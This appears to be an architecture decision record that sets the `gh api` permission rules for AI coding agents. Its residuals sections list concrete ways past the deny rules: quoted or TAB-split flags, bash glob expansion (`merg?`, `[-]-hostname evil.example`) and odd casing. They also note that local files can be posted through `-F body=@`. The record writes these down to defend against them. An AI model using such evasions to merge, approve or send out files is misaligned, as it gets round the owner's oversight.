# ADR-0070: Agents may make the tracker acts through `gh api`; merges stay the owner's

- **Status:** ~~proposed~~ accepted (the owner ratified it on 2026-12-17,
  [«ratifiquei»](https://github.com/tedeuxx/mhw/issues/682#issuecomment-7824549617)); its
  2026-12-19 amendment, which allows the merge endpoint, ~~awaits his ratification~~ was ratified by him
  on 2026-12-19 ([«Ratifico»](https://github.com/tedeuxx/mhw/issues/692#issuecomment-7869832453))
- **Deciders:** the owner, who chose «Liberar só atos de tracker» on 2026-12-17 in a cloud session
  ([#682](https://github.com/tedeuxx/mhw/issues/682)); written by the session agent for his ratification
- **Date:** 2026-12-17
- **Amends:** [ADR-0048](0048-the-baseline-renders-the-gh-api-rules.md) (the baseline's `gh api` rule set
  allows two more endpoints and denies three sub-paths of them)

## Context and problem

ADR-0048 set the owner's `gh api` rule set: reads pass, writes are denied except the milestones endpoint.
It denies the four write methods spelled method first (`gh api -X PATCH …`, `-XPATCH`, `--method PATCH`,
`--method=PATCH`, the same for POST, PUT and DELETE) and allows `gh api repos/<owner>/<repo>/milestones*`
for each repository the overlay names. A write spelled endpoint first to any other endpoint is neither
denied nor allowed, so it is asked (ADR-0048, residuals).

The owner is moving his work to Claude Code cloud sessions (#680), operated from the claude.ai app. On
2026-12-17, in a cloud session on mhw v11.0.0 (Claude Code 2.1.352, permission mode `acceptEdits`), the
method-first denies refused four tracker acts the owner asked for: closing #581, #582 and #561
(`gh api -X PATCH repos/…/issues/N`), editing the body of #681 (`gh api -X PATCH repos/…/pulls/681`) and
merging #679 (`gh api -X PUT repos/…/pulls/679/merge`). Writes spelled endpoint first with fields and no
`-X` (`gh api repos/…/issues/N/comments -f body=…`, `gh api repos/…/pulls -f …`, `gh api repos/…/issues
-f …`) ran in the same session. Whether the owner was shown a prompt for them is not visible from inside
the session; the rule set says they are asked. Every tracker act therefore fell to the owner by hand, in
the app, while the loop's own rules (the delivery contract in `AGENTS.md`) expect agents to keep the
tracker current.

He was offered three paths: allow only the tracker acts, keep every write denied and close the gap, or
lift the write denies. He chose the first: *"Permite fechar e reabrir Issues e editar o corpo de PR; merge
no main continua só seu. Fecha a brecha do POST implícito."*

## Decision drivers

- The tracker is the bus (commandment 4): an agent that cannot close, reopen, comment or edit a pull
  request body cannot keep it true, and the owner becomes the courier.
- Reversible acts only. Closing an Issue, reopening it and editing a body are undone in one act; a merge,
  a release, a repository setting or a delete is not.
- A deny beats an allow, and an ask beats an allow, in Claude Code. A rule cannot say "deny every write
  except these": only narrow allows beside narrow denies.
- No new hook: hooks are kept for existential risk (ADR-0035), and this is convenience with bounded harm.
- The same rule set in every harness the baseline renders to, and each gap stated (principle 1).

## Considered options

1. **Allow the tracker endpoints, spelled endpoint first, and deny their irreversible sub-paths.** For
   each repository the overlay names, allow `gh api repos/<owner>/<repo>/issues*` and
   `gh api repos/<owner>/<repo>/pulls*`; deny, for any repository, the merge endpoint
   (`gh api repos/*/pulls/*/merge*`), the review endpoint (`gh api repos/*/pulls/*/reviews*`, so an agent
   cannot approve a pull request) and DELETE on those endpoints spelled endpoint first. The method-first
   denies stay, so the skills spell a write endpoint first. Trade-off: the implicit-write gap is narrowed
   to the endpoints the owner did not name, not closed (see below).
2. **Remove the four method-first denies.** Every write is then asked, never refused. Trade-off: the agent
   still cannot act without the owner's click, and a merge or a delete is one approval away. Rejected:
   it moves the work back to the owner and widens what is one click from happening.
3. **Close the gap with ask rules for every endpoint-first write** (`Bash(gh api * -f *)`,
   `Bash(gh api * -X *)`, and the like). Rejected: an ask beats an allow, so the tracker allows in option 1
   would be asked too, and the owner's decision would have no effect.
4. **A PreToolUse hook that reads the endpoint and the method.** It could separate every spelling.
   Rejected: hooks are reserved for existential risk (ADR-0035).

## Decision outcome

Chosen: option 1.

- `global/gh-api.conf` gains `allow-endpoint issues` and `allow-endpoint pulls`, rendered like
  `milestones`: per overlay repository, endpoint first, at user level, Claude Code `permissions.allow` and
  Kiro allowed patterns; Codex has no rendering (a token is exact), so there the calls stay asked.
- A new kind, `deny-subpath`, denies for every repository: ~~`pulls/*/merge`,~~ `pulls/*/reviews`, and
  `-X DELETE` and `--method DELETE` on `issues` and `pulls` spelled endpoint first. Claude Code
  `permissions.deny`; Kiro, where it can carry a deny; Codex, none (stated).
  *Amended 2026-12-17, in the slice that implements this record:* the DELETE values are
  `issues*DELETE` and `pulls*DELETE`, rendered `Bash(gh api repos/*/issues*DELETE*)` and
  `Bash(gh api repos/*/pulls*DELETE*)`: they read `DELETE` anywhere after the endpoint, so the four
  spellings gh accepts (`-X DELETE`, `-XDELETE`, `--method DELETE`, `--method=DELETE`), a quoted method, a
  combined short group (`-iXDELETE`) and a method-override header are all refused; the price is that a
  field value holding `DELETE` is refused too. The Claude Code denies are rendered whether or not the
  overlay names a repository. ~~Kiro allowed patterns~~ ~~Kiro, where it can carry a deny~~ The Kiro agent
  carries no deny, so Kiro renders less instead: the CLI 2.x patterns name only the paths of the tracker
  acts (`issues[/<n>[/comments]]`, `issues/comments/<n>`, `pulls[/<n>]`) and admit a method only as an exact
  upper-case pair naming GET, POST or PATCH, with no short-option token holding an X or an H; ~~the V3 rule
  excludes the four sub-path globs and any `-` after the issues or pulls path, so on V3 only an option-free
  call (a read) is allowed and every tracker write is asked. A V3 glob cannot separate PATCH from a method
  in another case, which is why V3 admits no option at all.~~ *(Struck 2026-12-17, PR #684 lens, K1c: an
  option-free V3 call still admitted `*XDELETE`, which bash expands into `-XDELETE` when such a file
  exists, and no V3 exclude can name a literal `*`.)* Kiro V3 renders no tracker allow: every issues and
  pulls call is asked there.
  *Amended 2026-12-17 (PR #684, agents-lead lens, K1):* the CLI 2.x tail, for every endpoint milestones
  included, also refuses `'`, `"` and `\` anywhere, because bash strips them before gh reads its argv, so
  `"-XDELETE"`, `''-XDELETE`, `\-XDELETE`, `"--method=DELETE"` and `"--hostname" host` were admitted as
  tokens not starting with `-`. Whether Kiro matches the raw command string or the unquoted argv is not
  measured; ~~the refusal holds either way~~ the refusal is shown to hold only against the raw string, by
  the test's model (amended 2026-12-17, PR #684 lens, K1b: what Kiro would match after its own word
  splitting is not known, so nothing is claimed for it). *Amended the same day (K1b):* bash also splits
  words on TAB, so `-f a=b<TAB>-XDELETE` and `-F body=@f<TAB>--hostname<TAB>h` passed the tail too. The
  plain space is now the tail's only whitespace: every control character (`\x00`-`\x1f`, TAB, VT and FF
  among them, and `\x7f`) and every other Unicode whitespace is refused, for every endpoint. Which regular
  expression engine Kiro runs the pattern with is not measured either. *Amended the same day (K1c), which
  ends the series by construction:* bash also expands a glob into a flag when a file of that name exists
  in the working directory (`[-]XDELETE`, `?XDELETE`, `*XDELETE`, `[-]-hostname`; measured by the lens on
  the Kiro 2.x pattern with bash). The 2.x tail no longer lists refused characters: every token is built
  from a positive class, letters, digits and `_ @ = , : / + % . -`, with the plain space as the only
  separator, so no quote, backslash, other whitespace, control, glob or other shell character is admitted.
  A value holding any other character is asked.
- The method-first denies of ADR-0048 stay. The method skills write endpoint first.
- ~~**Merging stays the owner's, into `rc/next` as well as `main`.**~~ A prefix rule cannot see a pull
  request's base, so `pulls/N/merge` cannot be allowed for `rc/next` alone. ~~This conflicts with the
  delivery contract's "agents merge slices into `rc/next`": until the owner decides otherwise, that line is
  an instruction~~ ~~the floor prevents~~ ~~the baseline's `gh api` rule set prevents for a merge through
  `gh api`~~ (*amended 2026-12-17, PR #684 lens: the sub-path denies are user-level rules rendered by the
  baseline from `global/gh-api.conf`, not entries of `deny-floor.conf`*)~~, and the agent hands the merge to
  him as one action line.~~ *(Struck by the 2026-12-19 amendment below, ratified: the owner decided
  otherwise, and the merge endpoint is allowed for both bases.)*
- **Residuals of the rendered rules, not measured** (stated in `src/render/gh-api.js` and named as rows
  of `test/render/gh-api.test.js`): on Claude Code a method in another case (`-X delete`), a merge path in
  another case (`pulls/1/MERGE`) and a percent-encoded one (`pulls/1/%6derge`; ADR-0048 records that
  `%2e%2e` passes the permission layer) are matched by the issues/pulls allow and by no deny; whether gh
  and the forge turn them into a delete or a merge was not measured. A `-F body=@<file>` or `--input`
  body publishes a readable local file into an Issue or a pull request of a named repository with no
  prompt, as `-F description=@<file>` does for a milestone.
- **A flag bash expands from a glob is not bounded on Claude Code** (PR #684 lens, K1c): a text deny reads
  the command as written, and `[-]XPUT` or `--host*` becomes `-XPUT` or `--hostname` only when bash finds
  a file of that name. The host bound now reads `Bash(gh api *hostname*)` (it was `*--hostname*`; the
  lens ran `gh api repos/o/r/pulls/1 -F body=@f [-]-hostname evil.example` on Claude Code 2.1.352 with no
  prompt), which catches a glob that keeps the word, and the DELETE denies read the word too; a glob that
  drops the word (`[-]XPUT` on an allowed endpoint, `--host*`) is allowed on Claude Code, and `--host*`
  on a milestone by the Kiro V3 match. The test pins both as `RESIDUAL` rows.
  *Amended 2026-12-18 (PR #684 lens, K1d; the owner's ruling «Declarar residual»):* the same holds for a
  glob in the **path**. With files named `merge` or `reviews` in the working directory, `gh api
  repos/o/r/pulls/1/merg? -X PUT` and `gh api repos/o/r/pulls/1/review? -f event=APPROVE` ran on Claude Code
  2.1.352 with no prompt, and gh received the real path (measured with a stub gh; no forge call). No text
  deny converges (`[m]erge`, `m?rge`, `*erge`). So the merge and review denies hold against the plain
  spelling, not against a deliberate two-step evasion (write a file, then glob), like the rest of the floor
  ("a prefix floor, not a wall", ADR-0016). In general: any word bash expands from a glob, the path
  included, gets past a text deny of this rule set: the merge and review sub-paths (`merg?`, `[m]erge`,
  `review?`) and the `..` bound (`.?`, where bash's `globskipdots`, on by default since 5.2, may stop it;
  not measured). The test pins each as a `RESIDUAL` row.
- **The implicit-write gap is narrowed, not closed.** After this change, the writes an agent can make
  without a prompt are the ones the owner chose. A write spelled endpoint first to any other endpoint
  (labels, milestones aside, settings, hooks, releases spelled through the API) stays asked, as ADR-0048
  says. Closing it fully needs option 3 or 4, both rejected above.

## Consequences

- Good: an agent closes, reopens and comments on Issues, opens pull requests and edits their bodies,
  in a cloud session and on the workstation alike, without the owner as courier.
- Good: ~~a merge, a review approval and a delete through these endpoints are refused, not asked.~~
  *Amended 2026-12-18 (K1d):* ~~a merge,~~ a review approval and a delete through these endpoints, in their
  plain spelling, are refused, not asked; a deliberate glob evasion is not (see the residuals above).
  *(The merge struck by the ratified 2026-12-19 amendment: it is allowed.)*
- Bad: other endpoint-first writes stay asked, not refused; a careless approval still goes through.
- Bad: Codex gets neither the allows nor the sub-path denies (its rules match exact tokens); there, every
  endpoint-first write stays asked.
- Bad (added with the implementation): ~~Kiro V3 allows only the option-free tracker reads~~ Kiro V3
  allows no tracker call (struck 2026-12-17, PR #684 lens, K1c), and CLI 2.x only the named paths with
  GET, POST and PATCH from a positive character class; every other tracker call is asked there.
- ~~Bad: the delivery contract and~~ ~~the floor~~ ~~the baseline's `gh api` rule set (user level, not
  `deny-floor.conf`; amended 2026-12-17, PR #684 lens) disagree on `rc/next` merges until the owner rules
  on it.~~ *(Struck by the ratified 2026-12-19 amendment: he ruled.)*
- Neutral: ~~ADR-0048 is itself still proposed; ratifying this record ratifies its rule set as amended here.~~ *(2026-12-19: the owner ratified ADR-0048 itself, #692.)*

## Evidence plan

Written and tested only once the slice lands: render tests in throwaway homes, one per allow and deny,
each mutation-checked. Then a canary in a fresh cloud session after a release (ADR-0022): closing and
reopening a test Issue passes, editing a pull request body passes, ~~`gh api repos/…/pulls/N/merge -X PUT`
is refused~~ (struck by the ratified 2026-12-19 amendment, which carries its own canary). Until then,
*written* at most.

## Amendment 2026-12-19: `quality-assurance` merges through the merge endpoint

- **Status of this amendment:** ~~proposed, awaiting the owner's ratification. The record stays accepted
  as written above until he ratifies it; its title's "merges stay the owner's" is reversed by this
  amendment and is left unchanged until then.~~ accepted: the owner ratified it on 2026-12-19
  ([«Ratifico»](https://github.com/tedeuxx/mhw/issues/692#issuecomment-7869832453)), choosing it over waiting for the rulesets of #607. The title's "merges stay the
  owner's" is reversed by this amendment; the title is kept so the record keeps its name.
- **Deciders:** the owner, on [#682](https://github.com/tedeuxx/mhw/issues/682)
  ([7869154185](https://github.com/tedeuxx/mhw/issues/682#issuecomment-7869154185),
  [7869157352](https://github.com/tedeuxx/mhw/issues/682#issuecomment-7869157352),
  [7869162358](https://github.com/tedeuxx/mhw/issues/682#issuecomment-7869162358)) and in the
  requirements document's revision 5, section 0a, decisions 2, 3 and 30; written by `tech-lead`.

**Context.** He decided that merge readiness is judged objectively and that `quality-assurance` executes
every merge: slices into `rc/next` and the release candidate into `main`, where a high-risk release
candidate waits for his go, cited by the URL of his own comment (decisions 2, 3, 6 and 7). His main
runtime is now a Claude Code cloud session (decision 1), and there `gh pr merge` is refused: the session
returns HTTP 403 for GitHub GraphQL (measured 2026-12-19 on a `gh issue view` call; `gh pr merge` uses the
same API). The only merge route left is REST, `gh api repos/<o>/<r>/pulls/<n>/merge -X PUT`, and this
record's `deny-subpath` denies `pulls/*/merge` for every repository. The deny now blocks the route he
chose, not an agent acting against him.

**Decision (decision 30).** The `pulls/*/merge` sub-path deny is removed from `global/gh-api.conf`. The
existing `allow-endpoint pulls` then covers the merge, spelled endpoint first, for each repository the
overlay names. The method-first denies of ADR-0048 stay, so the merge is spelled
`gh api repos/<o>/<r>/pulls/<n>/merge -X PUT -f merge_method=merge`. The review endpoint
(`pulls/*/reviews*`) and the DELETE denies stay denied. Kiro and Codex change nothing: Kiro's CLI 2.x
patterns name no merge path and V3 allows no tracker call, and Codex renders no rule, so a merge there
stays asked.

**Strongest rejected alternative: keep the deny and let the owner merge every pull request.** It keeps a
refusal in front of the trunk, at the cost of his decision: he stays the courier of every slice, which
decision 11 takes him out of, and the loop stops at each merge until he is present. Rejected by him.

**Consequences.**

- Good: `quality-assurance` merges from a cloud session and on the workstation without a prompt, so the
  loop runs through merge without the owner, as decisions 2 and 3 ask.
- Good: the plain-spelling merge-path glob residual above stops mattering; the review residual remains.
- Bad: any agent session in a named repository can merge any pull request there, `rc/next` and `main`
  alike, with no prompt; a prefix cannot see the base or who is acting. What protects `main` is then the
  `quality-assurance` verdict and the instruction that only it merges, and that a high-risk release
  candidate waits for the owner's cited go. Both are instructions; ~~nothing mechanical holds either while
  the rulesets declared in `global/github-repo-settings.json` (required checks, `review/*` statuses) are
  not applied (#607).~~ nothing mechanical holds either. *(Corrected 2026-12-19, the owner's decision on
  PR #708, [«Bypass só via PR»](https://github.com/tedeuxx/mhw/pull/708#issuecomment-7872960828), answering the `harness-engineer` lens finding F1: the
  struck clause implied that applying the rulesets would hold `main` mechanically. It would not.)* Even
  with the rulesets applied, agents act with the owner's admin credential, which the `main` ruleset's
  one bypass actor (the repository admin role) covers, so a release-candidate merge by an agent is held
  by the `quality-assurance` verdict and the high-risk rule, which are instructions, not by a mechanical
  refusal. The bypass is now `pull_request` (`global/github-repo-settings.json`), which closes only a
  direct push to `main`; ~~a merge through a pull request, `--admin` included, still passes it.~~ *(Amended
  2026-12-26: the bypass is removed, [ADR-0045](0045-delivery-route-on-github-rulesets-and-a-skill.md), amendment of
  that date. The required checks then hold such a merge; the high-risk rule stays an instruction.)*
- Bad: a squash or rebase through `merge_method` is refused only by the repository setting
  (`allow_squash_merge: false` in `global/github-repo-settings.json`, applied by the owner and read by
  `mhw check`), not by any rule here; where the setting is not applied, nothing refuses it.

**Evidence level.** ~~Written. Nothing is implemented: the rule change, its render tests and the brief
change are slice [#699](https://github.com/tedeuxx/mhw/issues/699).~~ *Amended 2026-12-19 (#699):* written
and tested: `global/gh-api.conf` drops the merge deny, `SUBPATHS` no longer admits it, and
`test/render/gh-api.test.js` renders the rules in a throwaway home and asserts `pulls/*/merge` allowed and
`pulls/*/reviews` denied; the `quality-assurance` brief and the `scm` skill name the REST merge. Not
installed, and the canary below is not run. Canary after its release, in a fresh
cloud session (ADR-0022): `gh api repos/…/pulls/N/merge -X PUT -f merge_method=merge` on a test pull
request runs without a prompt, and `gh api repos/…/pulls/N/reviews -f event=APPROVE` is still refused.

## Links

- [#682](https://github.com/tedeuxx/mhw/issues/682), [#680](https://github.com/tedeuxx/mhw/issues/680)
- [ADR-0048](0048-the-baseline-renders-the-gh-api-rules.md), [ADR-0035](0035-workstation-blueprint-reconciliation.md),
  [ADR-0022](0022-restart-after-active-customization-changes.md)

## Amendment 2026-12-24: the review and DELETE denies live in the deny list ([#759](https://github.com/tedeuxx/mhw/issues/759))

Status: accepted with the merge of the pull request that adds it, under the owner's [standing authorization](https://github.com/tedeuxx/mhw/issues/757#issuecomment-8038442547) of 2026-12-24, as it carries out decision 62 of revision 6.

The two denies this record asked for are now patterns of `global/permissions.json`, wider than before: every DELETE through `gh api`, in lower or mixed case too,
milestones included, and the reviews of any pull request. What is allowed does not change. See
[ADR-0048](0048-the-baseline-renders-the-gh-api-rules.md), amendment of the same date.
